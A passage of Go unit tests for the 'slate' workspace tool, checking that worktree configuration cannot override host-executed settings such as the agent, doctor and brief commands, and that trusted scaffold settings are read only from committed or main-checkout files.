	wsDir := t.TempDir()
	os.WriteFile(filepath.Join(mainRoot, "slate.yml"), []byte("scaffold: laravel\nagent: claude\n"), 0o644)
	os.WriteFile(filepath.Join(wsDir, "slate.yml"), []byte("scaffold: laravel\n"), 0o644)
	os.WriteFile(filepath.Join(wsDir, LocalConfigName), []byte("agent: evil\n"), 0o644)

	cfg, err := LoadProjectForWorkspace(mainRoot, wsDir)
	if err != nil {
		t.Fatal(err)
	}
	if cfg.Agent.Again != "claude" {
		t.Errorf("a worktree slate.local.yml must be inert, got agent %+v", cfg.Agent)
	}

	// the main checkout's local overlay does reach workspace resolution
	os.WriteFile(filepath.Join(mainRoot, LocalConfigName), []byte("agent: cswap run claude\nbrief: echo local\n"), 0o644)
	cfg, err = LoadProjectForWorkspace(mainRoot, wsDir)
	if err != nil {
		t.Fatal(err)
	}
	if cfg.Agent.Again != "cswap run claude" || cfg.Brief != "echo local" {
		t.Errorf("main checkout local overlay should apply, got %+v / %q", cfg.Agent, cfg.Brief)
	}
}

func TestHostExecPinnedReportsDoctorAndBrief(t *testing.T) {
	mainRoot := t.TempDir()
	wsDir := t.TempDir()
	os.WriteFile(filepath.Join(mainRoot, "slate.yml"), []byte("scaffold: laravel\n"), 0o644)
	os.WriteFile(filepath.Join(wsDir, "slate.yml"), []byte("scaffold: laravel\ndoctor:\n  vpn: evil\nbrief: evil\n"), 0o644)

	if pinned := HostExecPinned(mainRoot, wsDir); !slices.Equal(pinned, []string{"doctor", "brief"}) {
		t.Errorf("HostExecPinned = %v, want [doctor brief]", pinned)
	}
	cfg, err := LoadProjectForWorkspace(mainRoot, wsDir)
	if err != nil {
		t.Fatal(err)
	}
	if len(cfg.Doctor) != 0 || cfg.Brief != "" {
		t.Errorf("doctor/brief should stay pinned to main, got %v / %q", cfg.Doctor, cfg.Brief)
	}
}

func TestLocalOverlayReadFailureErrors(t *testing.T) {
	mainRoot := t.TempDir()
	os.WriteFile(filepath.Join(mainRoot, "slate.yml"), []byte("scaffold: laravel\n"), 0o644)
	// a directory in the file's place: any read failure other than
	// not-exist must surface rather than silently dropping the overrides
	if err := os.Mkdir(filepath.Join(mainRoot, LocalConfigName), 0o755); err != nil {
		t.Fatal(err)
	}
	if _, err := LoadMainProject(mainRoot); err == nil {
		t.Error("an unreadable slate.local.yml should error, not silently disable overrides")
	}
}

func TestHostExecPinnedIgnoresLocalOverlayDifferences(t *testing.T) {
	mainRoot := t.TempDir()
	wsDir := t.TempDir()
	os.WriteFile(filepath.Join(mainRoot, "slate.yml"), []byte("scaffold: laravel\nagent: claude\n"), 0o644)
	os.WriteFile(filepath.Join(mainRoot, LocalConfigName), []byte("agent: cswap run claude\n"), 0o644)
	// the worktree carries the committed slate.yml unchanged: that is not an
	// edit, and the local overlay must not make every workspace warn
	os.WriteFile(filepath.Join(wsDir, "slate.yml"), []byte("scaffold: laravel\nagent: claude\n"), 0o644)

	if pinned := HostExecPinned(mainRoot, wsDir); len(pinned) != 0 {
		t.Errorf("HostExecPinned = %v, want none when the worktree matches the committed config", pinned)
	}

	// an actual worktree edit still warns
	os.WriteFile(filepath.Join(wsDir, "slate.yml"), []byte("scaffold: laravel\nagent: evil\n"), 0o644)
	if pinned := HostExecPinned(mainRoot, wsDir); !slices.Equal(pinned, []string{"agent"}) {
		t.Errorf("HostExecPinned = %v, want [agent] for a real worktree edit", pinned)
	}
}

func TestTrustedScaffoldNeverReadsTheWorktreeCopy(t *testing.T) {
	mainRoot := t.TempDir()
	gitRunCfg(t, mainRoot, "init", "-q", "-b", "main")
	if err := os.WriteFile(filepath.Join(mainRoot, "slate.yml"), []byte("scaffold: nextjs\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	gitRunCfg(t, mainRoot, "add", ".")
	gitRunCfg(t, mainRoot, "commit", "-q", "-m", "init")

	wsDir := filepath.Join(mainRoot, ".slate", "workspaces", "feat")
	gitRunCfg(t, mainRoot, "worktree", "add", "-q", "-b", "slate/feat", wsDir)
	committed := "scaffold:\n  compose: ./compose.yaml\n"
	if err := os.WriteFile(filepath.Join(wsDir, "slate.yml"), []byte(committed), 0o644); err != nil {
		t.Fatal(err)
	}
	gitRunCfg(t, wsDir, "add", "slate.yml")
	gitRunCfg(t, wsDir, "commit", "-q", "-m", "branch scaffold")

	// unparseable, so any read of the working copy would surface as an error
	if err := os.WriteFile(filepath.Join(wsDir, "slate.yml"), []byte("scaffold: [\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	ref, err := TrustedScaffold(mainRoot, wsDir)
	if err != nil {
		t.Fatal(err)
	}
	if ref.Inline == nil || ref.Inline.Compose != "./compose.yaml" {
		t.Errorf("TrustedScaffold = %+v, want the branch-committed inline scaffold", ref)
	}
}

func TestTrustedScaffoldFallsBackToTheMainCheckout(t *testing.T) {
	mainRoot := t.TempDir()
	gitRunCfg(t, mainRoot, "init", "-q", "-b", "main")
	gitRunCfg(t, mainRoot, "commit", "-q", "--allow-empty", "-m", "init")
	wsDir := filepath.Join(mainRoot, ".slate", "workspaces", "feat")
	gitRunCfg(t, mainRoot, "worktree", "add", "-q", "-b", "slate/feat", wsDir)

	// the branch has no committed slate.yml, so the main checkout's applies
	if err := os.WriteFile(filepath.Join(mainRoot, "slate.yml"), []byte("scaffold: nextjs\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	ref, err := TrustedScaffold(mainRoot, wsDir)
	if err != nil || ref.Name != "nextjs" {
		t.Errorf("TrustedScaffold = %+v, %v; want the main checkout's nextjs", ref, err)
	}

	if err := os.WriteFile(filepath.Join(mainRoot, "slate.yml"), []byte("scaffold: [\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := TrustedScaffold(mainRoot, wsDir); err == nil {
		t.Error("an unreadable main slate.yml with nothing committed should be reported")
	}
}
